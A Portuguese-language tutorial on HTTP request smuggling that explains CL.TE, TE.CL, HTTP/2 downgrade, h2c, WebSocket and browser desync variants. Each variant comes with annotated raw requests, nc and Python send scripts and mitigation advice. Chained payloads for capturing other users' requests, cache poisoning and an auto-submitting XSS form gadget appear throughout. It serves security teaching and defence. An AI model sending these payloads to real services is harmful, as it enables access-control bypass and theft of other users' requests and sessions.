---
layout: post
title: "Guia: HTTP Request Smuggling"
description: "CL.TE, TE.CL, TE.TE, HTTP/2, WebSocket e Browser Desync: como ocorrem, payloads comentados e mitigação."
date: 2026-12-18
categories: [guia]
tags: [http, http2, request-smuggling, desync, websocket, proxy, seguranca-web]
---

# Guia: HTTP Request Smuggling

HTTP Request Smuggling explora diferenças na interpretação de requisições HTTP. Os mesmos bytes podem ser vistos como **uma requisição pelo proxy** e como **duas requisições pelo servidor de origem**.

O problema também aparece quando um servidor deixa parte do corpo sem consumir e reutiliza a conexão. Nesse caso, os bytes restantes podem alterar a interpretação da próxima requisição.

Os exemplos utilizam Bash no Linux/WSL, Burp Repeater e endereços ilustrativos. Substitua `app.test` e `192.0.2.10` pelo endereço do sistema autorizado. Os payloads dependem do comportamento vulnerável descrito em cada seção.

## Índice

1. [Fundamentos: corpo, conexões e protocolos](#fundamentos)
2. [CL.TE — Content-Length / Transfer-Encoding](#cl-te)
3. [TE.CL — Transfer-Encoding / Content-Length](#te-cl)
4. [TE.TE — interpretação diferente de Transfer-Encoding](#te-te)
5. [CL.CL — Content-Length conflitantes](#cl-cl)
6. [CL.0 — corpo ignorado pela origem](#cl-zero)
7. [0.CL — corpo ignorado pelo front-end](#zero-cl)
8. [Pause-based desync — dessincronização por pausa](#pause)
9. [H2.CL — HTTP/2 convertido com comprimento incorreto](#h2-cl)
10. [H2.TE — Transfer-Encoding indevido no downgrade](#h2-te)
11. [H2.0 — corpo HTTP/2 ignorado pela origem](#h2-zero)
12. [CRLF em HTTP/2 — injeção de cabeçalhos e requisições](#crlf)
13. [h2c smuggling — túnel HTTP/2 após upgrade](#h2c)
14. [WebSocket smuggling — upgrade rejeitado](#websocket)
15. [WebSocket + SSRF — resposta 101 forjada](#websocket-ssrf)
16. [Browser Desync — conexão do navegador](#browser)
17. [Request tunneling — alcance da requisição oculta](#tunneling)
18. [Encadeamentos: reflexão, cache e XSS](#encadeamentos)
19. [Burp, cURL e diagnóstico](#diagnostico)
20. [Glossário](#glossario)

<a id="fundamentos"></a>

## 1. Fundamentos: corpo, conexões e protocolos

### Onde começa a divergência

O **front-end** deste guia é o intermediário: proxy reverso, CDN, WAF ou balanceador. O **back-end** é o servidor que recebe a requisição encaminhada. Não estamos falando da interface HTML e do código JavaScript da página.

| Componente | Função | Onde pode falhar |
|---|---|---|
| Proxy reverso | Encaminha requisições para a origem | Interpreta ou reescreve cabeçalhos de forma diferente |
| WAF | Inspeciona e bloqueia requisições | Analisa somente a mensagem que seu parser reconhece |
| Balanceador | Distribui conexões e requisições | Reutiliza uma conexão que ficou dessincronizada |
| Servidor de origem | Processa a requisição HTTP | Confia em outro delimitador ou não consome o corpo |
| Cache | Guarda respostas para reutilização | Associa uma resposta incorreta à URL solicitada |

### Content-Length, chunked e CRLF

`Content-Length` informa o tamanho do corpo em **bytes**. Não conta os cabeçalhos nem a linha vazia que separa os cabeçalhos do corpo.

~~~http
POST /search HTTP/1.1
Host: app.test
Content-Length: 8

q=health
~~~

`q=health` tem **8 bytes ASCII**. Uma quebra de linha adicionada ao final altera essa contagem.

Com `Transfer-Encoding: chunked`, cada bloco começa com seu tamanho em hexadecimal. Um chunk de tamanho zero encerra os dados; sem trailers, o término completo é `0\r\n\r\n`.

~~~http
POST /search HTTP/1.1
Host: app.test
Transfer-Encoding: chunked

8
q=health
0

~~~

`\r\n`, ou CRLF, ocupa **dois bytes**. Nos blocos HTTP deste guia, as quebras de linha representam CRLF. Um `\r\n` escrito dentro de uma string JavaScript ou de `printf` precisa ser convertido em bytes pela ferramenta; os quatro caracteres literais não são equivalentes.

**Os números dos exemplos não podem ser reaproveitados depois de mudar host, caminho ou corpo.** Mais adiante há um exemplo que calcula o comprimento automaticamente.

### Keep-alive, pipelining e WebSocket

| Recurso | O que faz | Relação com smuggling |
|---|---|---|
| Keep-alive | Reutiliza uma conexão TCP para várias trocas HTTP | Permite que bytes pendentes afetem leituras seguintes |
| HTTP/1.1 pipelining | Envia várias requisições sem esperar cada resposta | Facilita visualizar a sequência; não é obrigatório para todo smuggling |
| Multiplexação HTTP/2 | Mantém streams independentes na mesma conexão | Diminui ambiguidades de framing; conversões para HTTP/1 ainda exigem validação |
| WebSocket | Mantém comunicação bidirecional após handshake | Um upgrade interpretado incorretamente pode criar um túnel indevido |

HTTP/2 usa frames, streams e sinalização de fim de stream. Os cabeçalhos são codificados com HPACK. A visualização `POST / HTTP/2` do Burp é uma representação legível, não a sequência textual enviada pela rede.

`Content-Length` pode existir em HTTP/2 e deve corresponder ao conteúdo recebido. `Transfer-Encoding: chunked` é proibido. O campo diferente `TE: trailers` é permitido.

### Como ler os nomes

Em `CL.TE`, o primeiro componente usa CL e o segundo usa TE. O mesmo raciocínio vale para `TE.CL`, `CL.0` e `0.CL`. O zero significa que um componente considera o corpo vazio. Em `H2.CL`, o front-end delimita por HTTP/2 e a origem por CL.

---

<a id="cl-te"></a>

## 2. CL.TE — Content-Length / Transfer-Encoding

**Como ocorre e onde está a falha**

O proxy usa `Content-Length` e encaminha todo o corpo. A origem usa `Transfer-Encoding`, encontra `0\r\n\r\n` e considera que a primeira requisição terminou. O restante pode virar uma segunda requisição.

**Exemplo de payload**

~~~http
POST / HTTP/1.1
Host: app.test
Content-Length: 45
Transfer-Encoding: chunked

0

GET /health HTTP/1.1
Host: app.test

~~~

- **Proxy:** os 45 bytes após a linha vazia são o corpo do POST.
- **Origem:** os primeiros 5 bytes encerram o corpo chunked.
- **Sobra:** `GET /health ...`, uma requisição de 40 bytes, é interpretada separadamente.

Este é o mesmo mecanismo que permite inserir um POST para `/contact.php` dentro do corpo de outro POST.

Para preservar CRLF e calcular o tamanho, em HTTP sem TLS:

~~~bash
python3 - <<'PY' | nc -N 192.0.2.10 8001
import sys

body = (
    b"0\r\n\r\n"
    b"GET /health HTTP/1.1\r\n"
    b"Host: app.test\r\n\r\n"
)
headers = (
    b"POST / HTTP/1.1\r\n"
    b"Host: app.test\r\n"
    + f"Content-Length: {len(body)}\r\n".encode()
    + b"Transfer-Encoding: chunked\r\n\r\n"
)
sys.stdout.buffer.write(headers + body)
PY
~~~

`len(body)` conta os bytes reais. `sys.stdout.buffer.write` não acrescenta uma quebra de linha. `nc -N`, na implementação OpenBSD do Ubuntu, encerra o lado de escrita ao receber EOF e continua permitindo a leitura da resposta.

**Mitigação**

Rejeitar mensagens ambíguas com CL e TE; corrigir o parser e a normalização entre os componentes. Se um intermediário processar a mensagem conforme as regras de transferência, deve remover o CL recebido antes de encaminhá-la e gerar framing consistente. Em erro de framing, fechar a conexão.

---

<a id="te-cl"></a>

## 3. TE.CL — Transfer-Encoding / Content-Length

**Como ocorre e onde está a falha**

O proxy usa chunked para encontrar o fim da requisição, mas encaminha bytes e cabeçalhos de modo que a origem usa CL. A origem termina a leitura antes do ponto reconhecido pelo proxy.

**Exemplo de payload**

~~~http
POST / HTTP/1.1
Host: app.test
Content-Length: 4
Transfer-Encoding: chunked

28
GET /health HTTP/1.1
Host: app.test


0

~~~

`28` em hexadecimal equivale a **40 bytes**, o tamanho da requisição interna completa. O corpo enviado é:

~~~text
28\r\nGET /health HTTP/1.1\r\nHost: app.test\r\n\r\n\r\n0\r\n\r\n
~~~

- **Proxy:** lê o chunk de 40 bytes, o CRLF de fechamento e o chunk zero.
- **Origem:** CL = 4 consome somente `28\r\n`.
- **Sobra:** começa em `GET /health`. O terminador chunked também sobra mais adiante e pode provocar erro posterior.

Esse comportamento pressupõe que a origem receba a representação chunked. Um proxy que a decodifica e reconstrói corretamente a mensagem muda o cenário.

**Mitigação**

Rejeitar o conflito CL/TE. Ao decodificar chunks, gerar um novo framing coerente; não preservar um CL incompatível nem encaminhar os delimitadores chunked como se fossem conteúdo comum.

---

<a id="te-te"></a>

## 4. TE.TE — interpretação diferente de Transfer-Encoding

**Como ocorre e onde está a falha**

Os dois componentes suportam TE, mas discordam sobre um cabeçalho duplicado, malformado ou obfuscado. Um deles pode reconhecer chunked e o outro ignorar TE ou usar CL.

**Exemplo de payload**

~~~http
POST / HTTP/1.1
Host: app.test
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: chunked1

28
GET /health HTTP/1.1
Host: app.test


0

~~~

Se o proxy aceitar o primeiro TE e a origem ignorar a codificação inválida usando CL, o resultado segue a lógica de TE.CL. Se ambos rejeitarem a mensagem, essa tentativa não demonstra smuggling.

`chunked1` não é uma codificação válida. O interesse do exemplo está na **diferença de tratamento**, não no nome específico. TE.TE também pode envolver um único campo e divergências na leitura dos chunks ou de suas extensões.

**Mitigação**

Rejeitar codificações inválidas e sequências de transferência não suportadas. Usar regras consistentes para campos repetidos e parsing de chunks, sem fallback silencioso para CL após um erro.

---

<a id="cl-cl"></a>

## 5. CL.CL — Content-Length conflitantes

**Como ocorre e onde está a falha**

Um componente usa o primeiro Content-Length e outro usa o último. Ambos delimitam por CL, porém escolhem comprimentos diferentes.

**Exemplo de payload**

~~~http
POST / HTTP/1.1
Host: app.test
Content-Length: 40
Content-Length: 0

GET /health HTTP/1.1
Host: app.test

~~~

Se o proxy escolher 40, o GET inteiro pertence ao corpo. Se a origem escolher zero, o GET começa outra requisição. Valores diferentes devem causar rejeição; repetir valores idênticos não demonstra essa divergência.

**Mitigação**

Rejeitar comprimentos conflitantes e valores inválidos. Não resolver a ambiguidade simplesmente escolhendo o primeiro ou o último campo.

---

<a id="cl-zero"></a>

## 6. CL.0 — corpo ignorado pela origem

**Como ocorre e onde está a falha**

O proxy respeita CL, mas a origem responde a uma rota sem consumir o corpo e deixa a conexão aberta. Os bytes do corpo podem ser lidos como nova requisição.

**Exemplo de payload**

~~~http
POST / HTTP/1.1
Host: app.test
Content-Length: 30

GET /redirect HTTP/1.1
Foo: x
~~~

O corpo exato é `GET /redirect HTTP/1.1\r\nFoo: x`, **30 bytes, sem CRLF final**. A requisição interna está incompleta de propósito: o restante pode se juntar à próxima requisição enviada na mesma conexão.

Um resultado observável é a próxima navegação receber a resposta de `/redirect`, inclusive um 404 se a rota não existir.

**Mitigação**

Consumir o corpo delimitado ou fechar a conexão. Isso vale também para rotas inexistentes, arquivos estáticos, redirecionamentos e respostas de erro. A aplicação não precisar do corpo não autoriza o servidor HTTP a abandoná-lo numa conexão reutilizável.

---

<a id="zero-cl"></a>

## 7. 0.CL — corpo ignorado pelo front-end

**Como ocorre e onde está a falha**

O front-end considera o corpo vazio, enquanto a origem espera CL bytes. Pode ocorrer por divergência de parsing ou por tratamento incorreto de respostas antecipadas. Frequentemente resulta em bloqueio: o proxy espera a resposta e a origem espera o corpo.

**Exemplo de sequência**

~~~http
GET /early-response HTTP/1.1
Host: app.test
Content-Length: 7

~~~

A rota `/early-response` é ilustrativa: teria de responder antes de ler o corpo e manter a conexão aberta. Se a origem continuar esperando os sete bytes e a requisição seguinte for:

~~~http
GET / HTTP/1.1
Host: app.test

~~~

os sete primeiros bytes, `GET / H`, podem ser consumidos como corpo da primeira. A leitura seguinte começa em `TTP/1.1` e falha.

Apenas enviar CL = 7 não cria a vulnerabilidade: é preciso comprovar que o front-end considera o corpo ausente e que a origem mantém esse estado pendente.

**Mitigação**

Sincronizar o reconhecimento do corpo, inclusive após respostas antecipadas. Fechar conexões incompletas e corrigir o estado do parser quando um servidor responde sem ter recebido todo o conteúdo.

---

<a id="pause"></a>

## 8. Pause-based desync — dessincronização por pausa

**Como ocorre e onde está a falha**

Uma pausa durante o envio faz a origem atingir seu timeout, responder e manter a conexão aberta. O proxy ainda considera que o corpo não terminou. Quando os bytes voltam a chegar, a origem pode interpretá-los como outra requisição.

**Exemplo de envio em duas etapas**

Primeiro, os cabeçalhos:

~~~http
POST / HTTP/1.1
Host: app.test
Content-Length: 30

~~~

Depois de uma pausa superior ao timeout de leitura da origem, envie:

~~~text
GET /redirect HTTP/1.1\r\nFoo: x
~~~

A pausa é parte do ataque; colar tudo e enviar de uma vez não reproduz o comportamento. No cenário com proxy, ele precisa encaminhar os dados progressivamente, continuar esperando durante a pausa e reutilizar a mesma conexão com a origem.

**Mitigação**

Encerrar a conexão após timeout de leitura de uma mensagem incompleta. Revisar o encaminhamento progressivo e os timeouts da cadeia. Um timeout isolado não é evidência suficiente de desync.

---

<a id="h2-cl"></a>

## 9. H2.CL — HTTP/2 convertido com comprimento incorreto

**Como ocorre e onde está a falha**

O proxy recebe o corpo por frames HTTP/2, mas preserva um Content-Length incompatível ao montar a requisição HTTP/1.1. A origem utiliza esse CL e interpreta o restante como outra mensagem.

**Exemplo no formato legível do Burp**

~~~http
POST / HTTP/2
Host: app.test
Content-Length: 0

GET /post/like/12315198742342 HTTP/1.1
Host: app.test
X: f
~~~

O cliente envia dados no stream, apesar do CL = 0. Se o proxy aceitar a mensagem e repassar esse comprimento, a origem entende que o primeiro POST não tem corpo. O GET passa a ocupar o início de outra requisição.

`X: f` pode absorver bytes da requisição seguinte quando o prefixo é deixado incompleto. O resultado depende das quebras de linha e da reutilização da conexão.

Uma resposta `302` para a página do post é um indício de execução dessa rota, mas não prova que o contexto de outro usuário foi afetado.

**Mitigação**

Rejeitar Content-Length incompatível com o conteúdo HTTP/2. Validar a requisição HTTP/1.1 gerada no downgrade. Preferir HTTP/2 também na conexão entre proxy e origem.

---

<a id="h2-te"></a>

## 10. H2.TE — Transfer-Encoding indevido no downgrade

**Como ocorre e onde está a falha**

O front-end aceita `Transfer-Encoding` em HTTP/2 e o encaminha para HTTP/1.1. O fim do stream e o fim dos chunks deixam de representar o mesmo limite.

**Exemplo no formato legível do Burp**

~~~http
POST / HTTP/2
Host: app.test
Transfer-Encoding: chunked

0

GET /health HTTP/1.1
Host: app.test

~~~

O front-end vê o corpo inteiro no stream. A origem usa o chunk zero para encerrar o POST e pode processar o GET separadamente.

Esta mensagem HTTP/2 é inválida. A vulnerabilidade depende de ela ser aceita e traduzida dessa maneira.

**Mitigação**

Rejeitar `Transfer-Encoding` em HTTP/2 e validar todos os campos proibidos antes do downgrade. Não confundir esse cabeçalho com `TE: trailers`, permitido em requisições HTTP/2.

---

<a id="h2-zero"></a>

## 11. H2.0 — corpo HTTP/2 ignorado pela origem

**Como ocorre e onde está a falha**

O proxy reconhece o corpo pelo stream HTTP/2. Após a conversão, a origem trata a requisição como sem corpo e reutiliza a conexão sem consumir os dados.

**Exemplo no formato legível do Burp**

~~~http
POST / HTTP/2
Host: app.test
Content-Length: 30

GET /redirect HTTP/1.1
Foo: x
~~~

O corpo tem 30 bytes, sem quebra final: aqui o CL é coerente. A falha ocorre quando a origem ignora o corpo. Isso diferencia o cenário do H2.CL, que explora comprimento inconsistente.

**Mitigação**

Corrigir o consumo do corpo na origem e o downgrade no proxy. Uma resposta antecipada deve consumir os bytes restantes de forma segura ou encerrar a conexão HTTP/1.1.

---

<a id="crlf"></a>

## 12. CRLF em HTTP/2 — injeção de cabeçalhos e requisições

**Como ocorre e onde está a falha**

Um proxy vulnerável aceita CRLF dentro de um campo HTTP/2 e o copia para HTTP/1.1. Bytes que eram parte do valor passam a delimitar novos cabeçalhos ou uma nova requisição.

O formato binário não torna CR e LF válidos em cabeçalhos HTTP/2: implementações corretas rejeitam esses valores.

**Exemplo: requisição externa**

~~~http
POST /hello HTTP/2
Host: app.test
Content-Length: 0
Foo: bar
~~~

No Inspector do Burp, substitua o **valor** de `Foo` pelo conteúdo abaixo. Cada quebra deve ser CRLF real:

~~~http
bar
Host: app.test
Content-Length: 0

GET /admin HTTP/1.1
X-Fake: a
~~~

- `bar` continua sendo o início do valor original.
- `Host` e `Content-Length: 0` completam os cabeçalhos do primeiro POST na representação HTTP/1.1.
- A linha vazia encerra esses cabeçalhos.
- `GET /admin` começa a requisição escondida.
- O final fica aberto para receber o que o proxy acrescenta após `Foo`.

A posição dos cabeçalhos inseridos pelo proxy importa. Duplicar Host sem observar a saída pode causar 400. Se o proxy acrescenta Host ao final, ele pode completar a segunda requisição; se a ordem for diferente, o payload precisa refletir essa diferença.

**Mitigação**

Rejeitar CR/LF e outros caracteres proibidos antes da serialização. Validar também pseudo-cabeçalhos, método, caminho e autoridade; essas entradas não podem alterar a estrutura HTTP/1.1. Aplicar autorização em `/admin` na própria aplicação.

---

<a id="h2c"></a>

## 13. h2c smuggling — túnel HTTP/2 após upgrade

**Como ocorre e onde está a falha**

O proxy encaminha um pedido legado de upgrade h2c para a origem. Depois do 101, passa a encaminhar bytes como túnel e deixa de aplicar as restrições HTTP às requisições internas.

h2c designa HTTP/2 sem TLS. O mecanismo legado de Upgrade foi descontinuado na especificação atual; implementações antigas ainda podem aceitá-lo. HTTP/2 sem TLS também pode começar por conhecimento prévio, sem esse upgrade.

**Exemplo com h2csmuggler**

~~~bash
python3 h2csmuggler.py \
  -x https://app.test:8200/ \
  https://app.test:8200/private
~~~

- `-x` indica o proxy e a URL inicial usada no upgrade.
- A última URL indica o recurso solicitado pelo túnel.
- `/` passa pela regra inicial; `/private` é solicitado depois da troca.

A ferramenta precisa estar instalada. O exemplo usa TLS até o proxy, como na configuração que permite encaminhar o upgrade h2c à origem; isso depende da implementação e não corresponde a uma negociação h2c normal do navegador.

**Mitigação**

Bloquear upgrades h2c desnecessários e impedir a passagem opaca de um protocolo que deveria continuar sujeito às ACLs. Manter autenticação e autorização na origem.

---

<a id="websocket"></a>

## 14. WebSocket smuggling — upgrade rejeitado

**Como ocorre e onde está a falha**

O proxy abre um túnel por causa do pedido de upgrade, mesmo quando a origem rejeita a negociação. O proxy acredita estar transportando WebSocket, mas a origem continua esperando HTTP.

**Exemplo com a mesma estrutura usada no terminal**

~~~bash
printf 'GET /socket HTTP/1.1\r\nHost: 192.0.2.10:8001\r\nSec-WebSocket-Version: 777\r\nUpgrade: WebSocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: nf6dB8Pb/BLinZ7UexUXHg==\r\n\r\nGET /flag HTTP/1.1\r\nHost: 192.0.2.10:8001\r\n\r\n' |
  nc -N 192.0.2.10 8001
~~~

- `printf` converte `\r\n` em delimitadores HTTP reais.
- `777` representa uma versão não suportada; a origem pode responder `426 Upgrade Required`.
- A linha vazia encerra o primeiro pedido.
- O segundo GET solicita `/flag` na mesma conexão.
- Os dois CRLF finais encerram os cabeçalhos desse GET.

O 426 não confirma um upgrade. A vulnerabilidade existe se o proxy entra em modo túnel apesar dessa resposta. Em configurações ainda mais permissivas, nem é necessário que a primeira rota implemente WebSocket.

**Mitigação**

Só mudar para túnel após negociação válida, considerando resposta, cabeçalhos e estado do protocolo. Uma allowlist de versões ajuda na validação, mas não corrige um proxy que ignora o resultado do handshake.

---

<a id="websocket-ssrf"></a>

## 15. WebSocket + SSRF — resposta 101 forjada

**Como ocorre e onde está a falha**

Uma função consulta uma URL controlável pelo usuário e propaga uma resposta 101 ao cliente. O proxy pode interpretá-la como upgrade, enquanto a aplicação continua usando HTTP.

SSRF sozinha não basta: a função precisa propagar status/cabeçalhos de modo a satisfazer a lógica vulnerável do proxy. Exibir o número 101 dentro de uma página HTML não cria o túnel.

**Exemplo: servidor de resposta**

~~~python
from http.server import BaseHTTPRequestHandler, HTTPServer

class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def do_GET(self):
        self.send_response(101)
        self.end_headers()

HTTPServer(("0.0.0.0", 5555), Handler).serve_forever()
~~~

Salve como `myserver.py` e execute `python3 myserver.py`. Esse servidor produz uma resposta 101 incompleta para WebSocket, suficiente apenas em implementações que a aceitam incorretamente.

**Payload HTTP/1.1**

~~~http
GET /check-url?server=http://192.0.2.20:5555/ HTTP/1.1
Host: app.test:8002
Sec-WebSocket-Version: 13
Upgrade: WebSocket
Connection: Upgrade
Sec-WebSocket-Key: nf6dB8Pb/BLinZ7UexUXHg==

GET /flag HTTP/1.1
Host: app.test:8002

~~~

`192.0.2.20` representa o servidor de resposta controlado no teste. O segundo GET precisa viajar na mesma conexão. Não adicione Content-Length abrangendo esse GET: isso pode transformá-lo em corpo da primeira requisição.

**Mitigação**

Corrigir a SSRF, restringir destinos de saída e impedir a propagação indevida de status de upgrade. Vincular a troca de protocolo a um endpoint WebSocket real; não confiar apenas no código 101.

---

<a id="browser"></a>

## 16. Browser Desync — conexão do navegador

**Como ocorre e onde está a falha**

O servidor responde sem consumir o corpo, mantém a conexão aberta e o navegador a reutiliza. A dessincronização acontece entre navegador e servidor; não exige dois proxies nem interferência numa conexão de outro cliente.

**Exemplo usado para observar a mudança de rota**

Abra a página do sistema autorizado e execute no console:

~~~javascript
fetch('http://app.test/', {
  method: 'POST',
  body: 'GET /redirect HTTP/1.1\r\nFoo: x',
  mode: 'cors'
});
~~~

O navegador envia um POST cujo corpo tem formato de prefixo HTTP. Se o servidor deixar esses bytes pendentes, uma requisição seguinte na mesma conexão pode completar o prefixo e receber a resposta de `/redirect`.

`fetch` não garante uma conexão específica. A reutilização depende do navegador, do pool de conexões e do comportamento do servidor. Um 404 só é evidência relevante quando corresponde à rota injetada e à sequência controlada.

`mode: 'cors'` controla o tratamento CORS. Não desativa redirecionamentos, não contorna SameSite e não garante envio de cookies. CORS, SameSite e a política de mesma origem têm funções diferentes.

**Mitigação**

Consumir todo o corpo ou fechar a conexão. Atualizar o servidor HTTP/framework e corrigir caminhos de resposta antecipada. XSS pode ampliar o impacto, mas desync sozinho não dá controle completo do navegador.

---

<a id="tunneling"></a>

## 17. Request tunneling — alcance da requisição oculta

**Como ocorre e onde está a falha**

Request tunneling descreve um uso de smuggling em que a requisição escondida é processada dentro do contexto da própria conexão. Mesmo sem compartilhar conexões entre usuários, o proxy pode ver um pedido e a origem processar dois.

Não exige Upgrade nem WebSocket. CL.TE ou injeção CRLF também podem produzir esse resultado.

**Exemplo**

~~~http
POST / HTTP/1.1
Host: app.test
Content-Length: 45
Transfer-Encoding: chunked

0

GET /health HTTP/1.1
Host: app.test

~~~

O proxy registra um POST; uma origem vulnerável processa também o GET. A capacidade de recuperar a resposta interna depende de como o front-end lida com respostas adicionais.

**Mitigação**

Corrigir a divergência de parsing e validar as mensagens encaminhadas. Desabilitar compartilhamento de conexões reduz certos ataques entre usuários, mas não elimina request tunneling.

---

<a id="encadeamentos"></a>

## 18. Encadeamentos: reflexão, cache e XSS

São formas de usar a falha, não novos nomes para CL.TE ou H2.CL.

### 18.1. Reflexão de cabeçalhos internos

**Como ocorre**

O proxy acrescenta cabeçalhos após um campo injetado. Uma segunda requisição transforma esses cabeçalhos em parte do parâmetro que a aplicação reflete.

**Exemplo: valor de Foo em um POST HTTP/2 para /hello**

~~~http
bar
Host: app.test
Content-Length: 0

POST /hello HTTP/1.1
Host: app.test
Content-Type: application/x-www-form-urlencoded
Content-Length: 300

q=
~~~

O final é exatamente `q=`, sem acrescentar uma linha vazia depois dele. Cabeçalhos inseridos pelo proxy após `Foo` podem acabar dentro do valor de `q`.

`300` é uma estimativa deliberada. Se o corpo disponível for menor, a origem pode esperar mais bytes; se for maior, a reflexão pode ser truncada. O resultado depende da ordem dos cabeçalhos, dos tamanhos e da conexão. Uma primeira resposta vazia pode pertencer ao POST externo.

**Mitigação:** corrigir a injeção CRLF e o framing. Evitar transportar segredos em cabeçalhos internos reduz a exposição, mas não corrige smuggling.

### 18.2. Request capture por Content-Length elevado

**Como ocorre**

Uma requisição interna para um formulário declara um corpo maior do que o conteúdo enviado. Numa conexão reutilizada, bytes de outra requisição podem completar esse corpo e ser armazenados junto ao campo.

**Exemplo: corpo de um POST CL.TE externo**

~~~http
0

POST /contact.php HTTP/1.1
Host: app.test
Content-Type: application/x-www-form-urlencoded
Content-Length: 500

username=test&query=
~~~

O final é `query=`, sem quebra adicional. O CL externo precisa abranger exatamente esse corpo; o CL interno de 500 faz a origem aguardar conteúdo adicional. Se o formulário grava `query`, os bytes incorporados podem aparecer no arquivo salvo.

A existência de `/submissions` e de arquivos com o conteúdo é específica da aplicação. Não é uma característica geral de request smuggling.

**Mitigação:** corrigir parsing e reutilização da conexão. Não registrar senhas/tokens em formulários ou logs; proteger o acesso aos arquivos armazenados.

### 18.3. Response queue poisoning e web cache poisoning

**Como ocorre**

Uma requisição externa produz duas respostas na origem. Se a segunda fica pendente e é associada à requisição seguinte, ocorre response queue poisoning. Se essa associação incorreta entra no cache, o efeito pode alcançar outros usuários.

**Exemplo de conteúdo enviado por upload em myjs.js**

~~~javascript
function showText() {
  document.getElementById('msg').textContent = 'CACHE_TEST_123';
}
~~~

O marcador permite observar a troca de arquivo sem depender de cookies ou de um servidor receptor.

Requisição externa HTTP/2 para `/static/text.js`:

~~~http
GET /static/text.js HTTP/2
Host: app.test
Pragma: no-cache
Foo: bar
~~~

Valor de `Foo`:

~~~http
bar
Host: app.test

GET /static/uploads/myjs.js HTTP/1.1
X-Fake: a
~~~

A intenção é fazer a origem responder primeiro com `text.js` e depois com `myjs.js`. Um novo GET para `/static/text.js`, na conexão que contém a resposta pendente, pode receber o segundo conteúdo e associá-lo à chave errada.

Verifique por outra conexão:

~~~bash
curl -ksS https://app.test/static/text.js
~~~

- `-k` ignora a validação do certificado, útil somente quando necessário no ambiente de teste.
- `-sS` oculta progresso e mantém mensagens de erro.
- O retorno precisa conter `CACHE_TEST_123`.

Ver o upload no Burp não prova que o cache foi alterado. O cache precisa armazenar a resposta e servi-la à requisição independente. `Pragma: no-cache` não é garantia universal de bypass; siga a política real do intermediário. TTL, chave, Host, porta e conexão influenciam o resultado.

**Mitigação:** corrigir a causa do desync, descartar conexões com respostas excedentes e invalidar objetos contaminados. Revisar chaves e elegibilidade do cache; o TTL curto limita a duração, não remove a vulnerabilidade.

### 18.4. Browser Desync combinado com XSS

**Como ocorre**

Uma página que interpreta conteúdo armazenado como HTML permite executar um gadget. O gadget envia um POST com bytes preparados para afetar a próxima leitura. A execução de JavaScript posterior exige um contexto que realmente interprete o conteúdo como script.

**Exemplo de formulário usado como gadget**

~~~html
<form id="btn" action="http://app.test/"
      method="POST" enctype="text/plain">
  <textarea name="GET http://192.0.2.20:1337/ HTTP/1.1
AAA: A">placeholder1</textarea>
  <button type="submit">Enviar</button>
</form>
<script>
  document.getElementById('btn').submit();
</script>
~~~

`text/plain` evita a codificação tradicional de formulário; o nome do campo carrega o prefixo e o navegador acrescenta `=placeholder1`. O servidor vulnerável precisa deixar esses bytes na conexão.

Um URI absoluto na linha GET não obriga qualquer servidor de origem a buscar esse endereço. O comportamento de roteamento e o contexto que recebe a resposta são requisitos adicionais da cadeia.

Para demonstrar execução no contexto esperado, um script de prova pode usar:

~~~javascript
console.log('DESYNC_XSS', location.origin);
~~~

Retornar JavaScript puro como `text/html` numa navegação não garante sua execução. O conteúdo precisa ocupar uma posição executável. `HttpOnly` impede leitura direta do cookie por JavaScript, mas não elimina XSS ou desync.

**Mitigação:** corrigir o consumo do corpo e o ponto de HTML/XSS, aplicar codificação contextual de saída e restringir scripts com CSP. Proteger cookies com HttpOnly, Secure e SameSite conforme o uso.

---

<a id="diagnostico"></a>

## 19. Burp, cURL e diagnóstico

### Preparar a requisição

1. Confirme endereço, porta, Host e protocolo. Após trocar o alvo, atualize também o destino configurado no Repeater.
2. Substitua a requisição inteira pelo exemplo quando indicado. Não cole um segundo POST depois do corpo de um formulário e mantenha os cabeçalhos antigos.
3. Desative `Update Content-Length` somente quando o exemplo depende de um valor controlado.
4. Em HTTP/2 com CRLF, edite o campo pelo Inspector. Nas interfaces que oferecem esse atalho, Shift + Enter insere a quebra.
5. O modo **kettled** indica que o pedido não pode mais ser representado fielmente como texto HTTP/1. Continue a edição pelo Inspector.
6. Preserve a conexão quando a técnica depende da sequência. Reenviar em outra conexão pode eliminar o efeito.
7. Registre uma requisição de controle e compare respostas, rotas e logs. Repita apenas para investigar uma hipótese concreta.

### Quando usar cURL ou nc

| Ferramenta | Uso adequado |
|---|---|
| cURL | Comparar respostas, verificar cache, testar Host e comportamento normal do endpoint |
| nc | Enviar bytes HTTP/1.1 em uma conexão TCP sem TLS |
| Burp Repeater | Controlar cabeçalhos, protocolo, sequência e valores HTTP/2 |
| Ferramenta com controle de envio parcial | Introduzir pausa entre cabeçalhos e corpo |

cURL pode normalizar ou recusar estruturas malformadas. `--http2` também pode negociar outra versão conforme o transporte e a instalação; confirme o protocolo efetivo. Não use nc puro contra uma porta HTTPS.

### Interpretar os resultados

| Resultado | Interpretação |
|---|---|
| 200 OK | A requisição recebeu resposta; não confirma smuggling |
| 302 para a rota interna | Indício de execução da rota; confirme a sequência e o contexto |
| 400 Bad Request | Parser rejeitou algum trecho; confira bytes, Host e CL |
| Timeout | Pode haver corpo incompleto, conexão dessincronizada ou problema comum de rede |
| 426 após tentativa WebSocket | Upgrade rejeitado; o proxy deve permanecer em HTTP |
| 101 | Pedido de troca de protocolo; sozinho não comprova handshake válido ou exploit |
| Resposta do upload apenas no Burp | Não prova cache poisoning |
| Conteúdo marcador servido por conexão independente | Evidência mais forte de cache alterado |
| Resultado aparece ao parar envios | Pode haver requisições aguardando corpo, timeout ou mudança de conexão; não prova uma causa específica |

---

<a id="glossario"></a>

## 20. Glossário

| Termo | Significado |
|---|---|
| ACL | Access Control List; regras que permitem ou negam acesso |
| ALPN | Negociação do protocolo de aplicação durante o handshake TLS |
| Back-end / origem | Servidor HTTP que recebe o pedido encaminhado pelo proxy |
| Cache poisoning | Armazenamento de conteúdo incorreto sob uma chave de cache |
| Chunk | Bloco de dados da codificação chunked, precedido pelo tamanho hexadecimal |
| CL | Content-Length; comprimento do corpo em bytes |
| CRLF | Carriage Return + Line Feed: bytes 0x0D e 0x0A |
| CSD | Client-Side Desync; dessincronização entre navegador e servidor |
| Desync | Divergência de estado ou dos limites das mensagens entre participantes |
| Downgrade HTTP | Conversão de uma requisição de uma versão HTTP para outra inferior |
| END_STREAM | Sinalização HTTP/2 de que o emissor terminou aquele stream |
| Framing | Regras que delimitam uma mensagem no fluxo de bytes |
